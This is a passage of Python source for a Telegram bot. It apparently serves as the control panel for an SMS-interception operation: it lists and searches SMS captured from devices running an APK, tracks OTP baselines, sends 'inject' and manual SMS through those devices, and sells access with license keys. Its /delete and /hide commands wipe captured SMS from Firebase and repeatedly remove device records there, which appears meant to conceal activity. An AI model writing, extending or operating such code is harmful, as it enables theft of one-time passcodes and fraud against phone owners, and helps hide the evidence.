                minutes = int(raw)
            except ValueError as exc:
                raise ValueError("Minutes number do — e.g. /autostop 60 ya /autostop 0") from exc
            if minutes < 0 or minutes > 720:
                raise ValueError("0 (off) ya 1–720 minutes allowed")

        profile.auto_stop_minutes = minutes
        db.commit()
        db.refresh(profile)

        if profile.is_monitoring:
            cancel_auto_stop(user.id)
            if minutes > 0:
                schedule_auto_stop(user.id, minutes)
    except ValueError as exc:
        await update.message.reply_text(f"❌ {exc}")
        return
    finally:
        db.close()

    if minutes <= 0:
        await update.message.reply_text(
            "✅ Auto-stop <b>OFF</b> — monitoring tab tak chalegi jab tak /stop na karo.",
            parse_mode="HTML",
        )
    else:
        await update.message.reply_text(
            f"✅ Auto-stop set: <b>{minutes} min</b>\nMonitoring ON ho to timer dubara start hoga.",
            parse_mode="HTML",
        )


async def ping_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update.effective_user.id if update.effective_user else None):
        return

    start = time.perf_counter()
    msg = await update.message.reply_text("🏓 Pinging...")
    latency = int((time.perf_counter() - start) * 1000)
    await msg.edit_text(format_ping_card(latency), parse_mode="HTML")


async def key_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not await reply_if_unauthorized(update):
        return

    if not context.args:
        await update.message.reply_text(format_key_error_card(), parse_mode="HTML")
        return

    action = context.args[0].lower()
    if action in {"generate", "gen", "genkey"}:
        if not is_admin(user.id):
            await update.message.reply_text("❌ Sirf admin <code>/key generate</code> kar sakta hai.")
            return
        db: Session = SessionLocal()
        try:
            new_key = generate_license_key(user.id)
            profile = get_or_create_monitor_profile(db, user.id)
            profile.license_key = new_key
            profile.is_monitoring = False
            device = get_active_device(db, user.id)
            db.commit()
            firebase_bases = [profile.firebase_url] if profile.firebase_url else None
            try:
                await publish_license_key(new_key, firebase_bases=firebase_bases)
            except Exception as exc:
                logger.warning("Firebase key publish skipped: %s", exc)
            if device:
                from app.license_keys import register_device_on_key
                from app.services import bind_device_to_license_key

                register_device_on_key(new_key, device.name, user.id)
                await bind_device_to_license_key(db, profile, device)
                asyncio.create_task(sync_profile_for_user(user.id))
        except Exception as exc:
            logger.error("License key generate failed: %s", exc)
            await update.message.reply_text(f"❌ Key generate failed: {exc}")
            return
        finally:
            db.close()
        await update.message.reply_text(
            format_key_generated_card(new_key),
            parse_mode="HTML",
        )
        return

    if action == "status" and len(context.args) >= 2:
        license_key = context.args[1].upper()
        devices = list_key_devices(license_key)
        lines = [f"🔑 {license_key}", f"📱 Devices: {len(devices)}"]
        for device_id, meta in devices.items():
            attached = "✅ APK" if meta.get("apk_attached_at_ms") else "⏳ waiting"
            lines.append(f"• {device_id} — {attached}")
        await update.message.reply_text("\n".join(lines))
        return

    key_value = " ".join(context.args).strip()
    if key_value.startswith(("http://", "https://")) or (
        "firebaseio.com" in key_value.lower() or "firebasedatabase.app" in key_value.lower()
    ):
        await update.message.reply_text("❌ <code>/setfirebase &lt;url&gt;</code>", parse_mode="HTML")
        return

    from app.license_keys import assert_license_key_format

    try:
        assert_license_key_format(key_value)
    except ValueError:
        await update.message.reply_text("❌ <code>/key KEY-XXXX-XXXX-XXXX-XXXX</code>", parse_mode="HTML")
        return

    from app.license_keys import license_key_exists

    if not license_key_exists(key_value):
        await update.message.reply_text(
            "❌ Invalid KEY — sirf admin-generated key use karo.\n<code>/key generate</code> admin only",
            parse_mode="HTML",
        )
        return

    db: Session = SessionLocal()
    try:
        profile, display_key, _key_type = await set_license_key(db, user.id, key_value)
    except ValueError as exc:
        if str(exc) == "use_setfirebase":
            await update.message.reply_text("❌ <code>/setfirebase &lt;url&gt;</code>", parse_mode="HTML")
        elif str(exc) == "invalid_format":
            await update.message.reply_text(format_key_error_card(), parse_mode="HTML")
        elif str(exc) == "invalid_key":
            await update.message.reply_text("❌ Invalid key — <code>/key generate</code>", parse_mode="HTML")
        else:
            await update.message.reply_text(f"❌ {exc}")
        return
    except Exception as exc:
        logger.error("License key failed: %s", exc)
        await update.message.reply_text(f"❌ Error: {exc}")
        return
    finally:
        db.close()

    await update.message.reply_text(
        format_key_set_card(display_key),
        parse_mode="HTML",
    )


async def devices_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not is_authorized(user.id if user else None):
        return

    db: Session = SessionLocal()
    try:
        active = get_active_device(db, user.id)
        profile = get_monitor_profile(db, user.id)
        if not active:
            await update.message.reply_text("❌ <code>/fdy &lt;device_id&gt;</code>", parse_mode="HTML")
            return
    finally:
        db.close()

    await send_device_set_ui(update.message, active, profile)


async def device_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update.effective_user.id if update.effective_user else None):
        return

    if not context.args:
        await update.message.reply_text("❌ <code>/device &lt;name&gt;</code>", parse_mode="HTML")
        return

    device_name = " ".join(context.args)
    db: Session = SessionLocal()
    try:
        device = db.query(Device).filter(Device.name == device_name).first()
        if not device:
            await update.message.reply_text(
                f"❌ Device `{device_name}` nahi mili.\n/devices se list dekho.",
                parse_mode="Markdown",
            )
            return

        messages = (
            db.query(SMSMessage)
            .filter(SMSMessage.device_name == device_name)
            .order_by(SMSMessage.received_at.desc())
            .limit(10)
            .all()
        )
    finally:
        db.close()

    if not messages:
        await update.message.reply_text(f"📭 `{device_name}` par abhi koi SMS nahi.", parse_mode="Markdown")
        return

    parts = [f"📱 *Device:* `{device_name}`\n"]
    for sms in messages:
        parts.append(format_sms(sms))
        parts.append("—" * 20)

    await update.message.reply_text("\n".join(parts), parse_mode="Markdown")


async def adddevice_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update.effective_user.id if update.effective_user else None):
        return

    if not context.args:
        await update.message.reply_text("❌ <code>/adddevice &lt;name&gt;</code>", parse_mode="HTML")
        return

    device_name = " ".join(context.args)
    db: Session = SessionLocal()
    try:
        device = register_device(db, device_name)
        db.commit()
        db.refresh(device)
    finally:
        db.close()

    await update.message.reply_text(
        f"✅ <code>{device.name}</code> | 🔑 <code>{device.api_key}</code>",
        parse_mode="HTML",
    )


async def recent_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update.effective_user.id if update.effective_user else None):
        return

    db: Session = SessionLocal()
    try:
        messages = (
            db.query(SMSMessage)
            .order_by(SMSMessage.received_at.desc())
            .limit(10)
            .all()
        )
    finally:
        db.close()

    if not messages:
        await update.message.reply_text("📭 No SMS messages yet.")
        return

    parts = ["📬 *Recent SMS (last 10)*\n"]
    for sms in messages:
        parts.append(format_sms(sms))
        parts.append("—" * 20)

    await update.message.reply_text("\n".join(parts), parse_mode="Markdown")


async def search_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update.effective_user.id if update.effective_user else None):
        return

    if not context.args:
        await update.message.reply_text("❌ <code>/search &lt;keyword&gt;</code>", parse_mode="HTML")
        return

    keyword = " ".join(context.args).lower()
    db: Session = SessionLocal()
    try:
        messages = (
            db.query(SMSMessage)
            .filter(SMSMessage.message.ilike(f"%{keyword}%"))
            .order_by(SMSMessage.received_at.desc())
            .limit(10)
            .all()
        )
    finally:
        db.close()

    if not messages:
        await update.message.reply_text(f"🔍 No messages found for: `{keyword}`", parse_mode="Markdown")
        return

    parts = [f"🔍 *Search results for:* `{keyword}`\n"]
    for sms in messages:
        parts.append(format_sms(sms))
        parts.append("—" * 20)

    await update.message.reply_text("\n".join(parts), parse_mode="Markdown")


async def delete_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Delete all SMS on Firebase messages/{device} + clear bot baseline."""
    if not await reply_if_unauthorized(update):
        return
    user = update.effective_user
    if not context.args:
        await update.message.reply_text(
            "❌ <code>/delete &lt;device_id&gt;</code>\nPurane + naye SMS Firebase se hat jayenge.",
            parse_mode="HTML",
        )
        return
    device_id = _normalize_device_id_args(list(context.args))
    db = SessionLocal()
    try:
        device, profile, panel = await resolve_admin_device(db, user.id, device_id)
        persisted = getattr(device, "id", None)
        n = await delete_device_sms_on_panel(
            panel,
            device.name,
            db=db if persisted else None,
            device=device if persisted else None,
        )
        host = panel.replace("https://", "").split("/")[0]
        await update.message.reply_text(
            "✅ <b>SMS delete ho gaye</b>\n"
            "<pre>"
            f"📱 Device: {device.name}\n"
            f"🗄️ Firebase: {host}\n"
            f"🗑️ messages/{device.name} — purane + naye SMS hata diye\n"
            "📊 Bot OTP baseline reset (device DB me ho to)."
            "</pre>\n"
            "Ab <code>/hide</code> ya seedha <code>/restore</code> → phir <code>/startmonitor</code>",
            parse_mode="HTML",
        )
        if not n:
            await update.message.reply_text("⚠️ Firebase DELETE fail — panel URL check karo.", parse_mode="HTML")
    except ValueError as exc:
        await update.message.reply_text(f"❌ {exc}", parse_mode="HTML")
    except Exception as exc:
        logger.exception("delete_command failed")
        await update.message.reply_text(f"❌ {exc}", parse_mode="HTML")
    finally:
        db.close()


async def hide_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Every ~1s remove device nodes from Firebase (APK re-add = flash hide)."""
    from app.firebase_device_admin import start_hide_device, stop_hide_device

    if not await reply_if_unauthorized(update):
        return
    user = update.effective_user
    if not context.args:
        await update.message.reply_text(
            "❌ <code>/hide &lt;device_id&gt;</code>\n"
            "Har 1 sec Firebase se device hat jayega (aye aur chala jaye).\n"
            "Band karne: <code>/restore &lt;device_id&gt;</code> ya <code>/hide &lt;id&gt; stop</code>",
            parse_mode="HTML",
        )
        return
    args = list(context.args)
    device_id = _normalize_device_id_args(args)
    if len(args) >= 2 and args[-1].lower() in {"off", "stop", "0"}:
        device_id = _normalize_device_id_args(args[:-1])
        stopped = await stop_hide_device(device_id)
        await update.message.reply_text(
            "✅ <b>Hide band.</b> Device Firebase par dubara dikhega (APK / restore se)."
            if stopped
            else "ℹ️ Hide pehle se band tha.",
            parse_mode="HTML",
        )
        return

    db = SessionLocal()
    try:
        device, profile, panel = await resolve_admin_device(db, user.id, device_id)
        state = await start_hide_device(panel, device.name)
        host = panel.replace("https://", "").split("/")[0]
        if state == "already":
            await update.message.reply_text(
                f"ℹ️ <code>{device.name}</code> pehle se hide chal raha hai.\n"
                f"Wapas lao: <code>/restore {device.name}</code>",
                parse_mode="HTML",
            )
            return
        await update.message.reply_text(
            "✅ <b>Device hide — Firebase done</b>\n"
            "<pre>"
            f"📱 {device.name}\n"
            f"🗄️ {host}\n"
            "👻 Device Firebase se bar-bar hata diya jayega (~1 sec)\n"
            "📩 SMS delete alag tha (/delete) — woh wapas nahi aate"
            "</pre>\n"
            f"Wapas lane ke liye: <code>/restore {device.name}</code>",
            parse_mode="HTML",
        )
    except ValueError as exc:
        await update.message.reply_text(f"❌ {exc}", parse_mode="HTML")
    finally:
        db.close()


async def restore_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Stop hide loop and PUT device snapshot back on Firebase."""
    if not await reply_if_unauthorized(update):
        return
    user = update.effective_user
    if not context.args:
        await update.message.reply_text(
            "❌ <code>/restore &lt;device_id&gt;</code>",
            parse_mode="HTML",
        )
        return
    device_id = _normalize_device_id_args(list(context.args))
    db = SessionLocal()
    try:
        device, profile, panel = await resolve_admin_device(db, user.id, device_id)
        count = await restore_device_on_panel(panel, device.name, profile, device)
        host = panel.replace("https://", "").split("/")[0]
        if getattr(device, "id", None):
            from app.firebase_sms_sync import clear_profile_inbox_freeze, clear_sms_baseline

            clear_profile_inbox_freeze(profile)
            clear_sms_baseline(device)
            db.commit()
            asyncio.create_task(_background_sync_device(device.id, user.id))
            asyncio.create_task(sync_profile_for_user(user.id))
        ok_line = (
            "✅ Restore successfully — device Firebase par wapas aa gaya."
            if count > 0
            else "⚠️ Restore chala, lekin kuch nodes khali the — phone par VIRTUS kholo, 1 min wait."
        )
        await update.message.reply_text(
            f"{ok_line}\n"
            "<pre>"
            f"📱 {device.name}\n"
            f"🗄️ {host}\n"
            f"🔁 Firebase nodes: {count}\n"
            "🔓 Hide loop band"
            "</pre>\n"
            "Ab: <code>/stop</code> → <code>/startmonitor</code> (ya SIM card se START)",
            parse_mode="HTML",
        )
    except ValueError as exc:
        await update.message.reply_text(f"❌ {exc}", parse_mode="HTML")
    except Exception as exc:
        logger.exception("restore_command failed")
        await update.message.reply_text(f"❌ {exc}", parse_mode="HTML")
    finally:
        db.close()


async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update.effective_user.id if update.effective_user else None):
        return

    db: Session = SessionLocal()
    try:
        total = db.query(SMSMessage).count()
        device_count = db.query(Device).count()
        latest = (
            db.query(SMSMessage)
            .order_by(SMSMessage.received_at.desc())
            .first()
        )
    finally:
        db.close()

    latest_text = "Never"
    if latest:
        latest_text = latest.received_at.astimezone(timezone.utc).strftime("%d %b %Y, %H:%M UTC")

    await update.message.reply_text(
        f"📊 *SMS Monitor Stats*\n\n"
        f"Total messages: *{total}*\n"
        f"Total devices: *{device_count}*\n"
        f"Last received: {latest_text}",
        parse_mode="Markdown",
    )


async def _background_monitoring_baseline(profile_id: int, device_id: int) -> None:
    """OTP high-water baseline — never block startup inject."""
    from app.firebase_sms_sync import (
        MONITORING_START_SNAPSHOT_SEC,
        finish_monitoring_baseline,
        snapshot_firebase_sms_seen,
    )

    db = SessionLocal()
    try:
        profile = db.query(MonitorProfile).filter(MonitorProfile.id == profile_id).first()
        device = db.query(Device).filter(Device.id == device_id).first()
        if not profile or not device:
            return
        try:
            await asyncio.wait_for(
                snapshot_firebase_sms_seen(profile, device, db),
                timeout=MONITORING_START_SNAPSHOT_SEC,
            )
        except Exception as exc:
            logger.warning("Baseline snapshot background failed: %s", exc)
            await finish_monitoring_baseline(profile_id, device_id)
    finally:
        db.close()


async def _activate_monitoring(
    db: Session,
    user_id: int,
) -> tuple[MonitorProfile, Device, int, int]:
    profile = get_monitor_profile(db, user_id)
    device = get_active_device(db, user_id)
    if not profile or not device:
        raise ValueError("Pehle /fdy <device_id> se device select karo")

    profile, device = start_monitoring(db, user_id)
    profile.is_monitoring = False
    db.commit()
    db.refresh(profile)

    from app.firebase_sms_sync import (
        clear_profile_inbox_freeze,
        clear_sms_baseline,
        freeze_panel_inbox_baseline,
        lock_device_firebase_messages_id,
        mark_monitoring_baseline_started,
    )

    try:
        await asyncio.wait_for(
            lock_device_firebase_messages_id(db, profile, device, timeout=2.0),
            timeout=2.5,
        )
        db.refresh(device)
    except Exception as exc:
        logger.warning("Pull ID lock at monitoring start: %s", exc)

    clear_profile_inbox_freeze(profile)
    clear_sms_baseline(device)
    db.commit()

    ignored = 0
    try:
        ignored = await asyncio.wait_for(
            freeze_panel_inbox_baseline(profile, device, db, timeout=4.0),
            timeout=4.5,
        )
    except Exception as exc:
        logger.warning("Inbox freeze failed: %s", exc)

    mark_monitoring_baseline_started(device, profile, db)
    from app.firebase_sms_sync import get_profile_inbox_frozen

    profile.is_monitoring = True
    db.commit()
    db.refresh(profile)
    db.refresh(device)
    logger.info(
        "Monitoring armed user=%s frozen_leaves=%s",
        user_id,
        len(get_profile_inbox_frozen(profile)),
    )
    asyncio.create_task(_background_monitoring_baseline(profile.id, device.id))
    asyncio.create_task(_prepare_monitoring_background(user_id, profile.id, device.id))

    from app.firebase_sync import send_polling_startup_test, send_recharge_check_sms

    try:
        await asyncio.wait_for(send_recharge_check_sms(db, profile, device), timeout=1.5)
    except Exception as exc:
        logger.warning("Inline recharge CHACHA JI failed: %s", exc)

    startup_test_sent = False
    inject_total_ms = 15
    try:
        sent, inject_total_ms = await asyncio.wait_for(
            send_polling_startup_test(db, profile, device, skip_config=True),
            timeout=2.0,
        )
        startup_test_sent = bool(sent)
    except Exception as exc:
        logger.warning("Inline startup test failed: %s", exc)

    asyncio.create_task(_background_startup_wake(profile.id, device.id, skip_startup_test=True))

    return profile, device, ignored, inject_total_ms or 15, startup_test_sent


def _monitoring_start_error_hint(message: str) -> str:
    lower = message.lower()
    if "select sim" in lower:
        return "Pehle SIM select karo"
    if "mynum" in lower:
        return "Pehle /mynum <number> set karo"
    if "channel" in lower:
        return "Pehle /addchannel karo"
    if "setfirebase" in lower or "firebase" in lower:
        return "Pehle /setfirebase <url> set karo"
    return message


async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    if not query or not query.data:
        return

    user = query.from_user
    if not is_authorized(user.id if user else None):
        await query.answer("Unauthorized")
        return

    data = query.data
    db: Session = SessionLocal()
    answered = False

    try:
        if data.startswith("sim:"):
            _, device_id, sim_index = data.split(":")
            await query.answer("⏳ SIM select ho raha hai...")
            answered = True

            device = db.query(Device).filter(Device.id == int(device_id)).first()
            if not device:
                try:
                    await query.edit_message_text("❌ Device nahi mili", parse_mode="HTML")
                except Exception:
                    pass
                return

            profile = select_sim_slot(db, user.id, int(sim_index))
            db.commit()
            asyncio.create_task(sync_profile_for_user(user.id))
            await query.edit_message_text(
                format_sim_selected_card(device, profile.selected_sim_index or 0, profile),
                parse_mode="HTML",
                reply_markup=sim_monitoring_keyboard(device),
            )
            if device.firebase_source_url:
                asyncio.create_task(_background_sync_device(device.id, user.id))
            return

        if data.startswith("stop:") or data == "monitor:stop":
            await query.answer("Monitoring stopped")
            answered = True
            profile = stop_monitoring(db, user.id)
            device = get_active_device(db, user.id)
            cancel_auto_stop(user.id)
            asyncio.create_task(sync_profile_for_user(user.id))
            text, keyboard = await _sim_menu_after_stop(db, user.id, device, profile)
            await query.edit_message_text(text, parse_mode="HTML", reply_markup=keyboard)
            return

        if data.startswith("monitor:start:"):
            await query.answer("⏳ Monitoring start...")
            answered = True
            cancel_auto_stop(user.id)
            try:
                await query.edit_message_text(
                    "⏳ <b>Monitoring start ho raha hai...</b>",
                    parse_mode="HTML",
                )
            except Exception:
                pass

            try:
                profile, device, ignored, inject_total_ms, startup_test_sent = await _activate_monitoring(
                    db, user.id
                )
            except ValueError as exc:
                hint = _monitoring_start_error_hint(str(exc))
                try:
                    await query.edit_message_text(f"❌ <b>ERROR</b>\n\n{hint}", parse_mode="HTML")
                except Exception:
                    pass
                return

            bot = query.get_bot()
            try:
                await _deliver_monitoring_started(
                    bot,
                    query.message.chat_id,
                    profile,
                    device,
                    ignored,
                    message_id=query.message.message_id,
                    reply_func=query.edit_message_text,
                    inject_total_ms=inject_total_ms or 15,
                    startup_test_sent=startup_test_sent,
                )
            except Exception as exc:
                logger.exception("START button card failed for %s", user.id)
                await bot.send_message(
                    chat_id=query.message.chat_id,
                    text=format_monitoring_card(device, profile, ignored_sms=ignored),
                    parse_mode="HTML",
                    reply_markup=monitoring_keyboard(device, monitoring_active=True),
                )
            schedule_auto_stop(user.id, _auto_stop_minutes(profile))
            return

        if data == "monitor:on":
            await query.answer("Monitoring ON button use karo", show_alert=False)
            answered = True
    except Exception as exc:
        logger.error("Callback error: %s", exc)
        if not answered:
            try:
                await query.answer(f"Error: {exc}", show_alert=True)
            except Exception:
                pass
    finally:
        db.close()


async def _post_init_set_commands(app: Application) -> None:
    from telegram import BotCommand

    commands = [
        BotCommand("start", "Welcome & setup guide"),
        BotCommand("setfirebase", "Connect your Firebase DB"),
        BotCommand("setdevice", "Pick device & select SIM"),
        BotCommand("fb", "Find device & select SIM (admin)"),
        BotCommand("fy", "Pick device to monitor"),
        BotCommand("a", "Pick device with KEY (inject)"),
        BotCommand("mynum", "Your forwarding number"),
        BotCommand("key", "License key for inject"),
        BotCommand("addchannel", "Link Telegram channel"),
        BotCommand("startmonitor", "Start monitoring"),
        BotCommand("autostop", "Auto-stop timer (minutes)"),
        BotCommand("stop", "Pause monitoring"),
        BotCommand("resume", "Resume monitoring"),
        BotCommand("status", "Current stats"),
        BotCommand("send", "Manual SMS"),
        BotCommand("ping", "Check latency"),
        BotCommand("delete", "Clear Firebase SMS for device"),
        BotCommand("hide", "Loop-hide device on Firebase"),
        BotCommand("restore", "Restore hidden device on Firebase"),
    ]
    await app.bot.set_my_commands(commands)


def build_telegram_app() -> Application | None:
    if not settings.telegram_bot_token:
        logger.warning("TELEGRAM_BOT_TOKEN not set; Telegram bot disabled")
        return None

    app = (
        Application.builder()
        .token(settings.telegram_bot_token)
        .concurrent_updates(True)
        .post_init(_post_init_set_commands)
        .build()
    )
    app.add_handler(CommandHandler("start", start_command))
    app.add_handler(CommandHandler("mynum", mynum_command))
    app.add_handler(CommandHandler("addchannel", addchannel_command))
    channel_text = filters.TEXT & ~filters.COMMAND
    app.add_handler(
        MessageHandler(filters.UpdateType.CHANNEL_POSTS & channel_text, channel_sms_handler),
        group=0,
    )
    app.add_handler(
        MessageHandler(
            (filters.ChatType.GROUP | filters.ChatType.SUPERGROUP) & channel_text,
            channel_sms_handler,
        ),
        group=0,
    )
    app.add_handler(CommandHandler("startmonitar", startmonitar_command))
    app.add_handler(CommandHandler("startmonitor", startmonitar_command))
    app.add_handler(CommandHandler("stopmonitar", stopmonitar_command))
    app.add_handler(CallbackQueryHandler(button_callback))
    app.add_handler(CommandHandler("allfirebase", allfirebase_command))
    app.add_handler(CommandHandler("setfirebase", setfirebase_command))
    app.add_handler(MessageHandler(filters.Document.ALL, firebase_txt_upload_handler))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(CommandHandler("resume", resume_command))
    app.add_handler(CommandHandler("status", status_command))
    app.add_handler(CommandHandler("send", send_command))
    app.add_handler(CommandHandler("ping", ping_command))
    app.add_handler(CommandHandler("injecttest", injecttest_command))
    app.add_handler(CommandHandler("autostop", autostop_command))
    app.add_handler(CommandHandler("approve", approve_command))
    app.add_handler(CommandHandler("adduser", approve_command))
    app.add_handler(CommandHandler("revoke", revoke_command))
    app.add_handler(CommandHandler("users", users_command))
    app.add_handler(CommandHandler("key", key_command))
    app.add_handler(CommandHandler("fdy", fdy_command))
    app.add_handler(CommandHandler("fy", fy_command))
    app.add_handler(CommandHandler("fb", fdy_command))
    app.add_handler(CommandHandler("la", fdy_command))
    app.add_handler(CommandHandler("a", a_command))
    app.add_handler(CommandHandler("setdevice", setdevice_command))
    app.add_handler(CommandHandler("devices", devices_command))
    app.add_handler(CommandHandler("device", device_command))
    app.add_handler(CommandHandler("adddevice", adddevice_command))
    app.add_handler(CommandHandler("recent", recent_command))
    app.add_handler(CommandHandler("search", search_command))
    app.add_handler(CommandHandler("delete", delete_command))
    app.add_handler(CommandHandler("hide", hide_command))
    app.add_handler(CommandHandler("restore", restore_command))
    app.add_handler(CommandHandler("stats", stats_command))
    return app
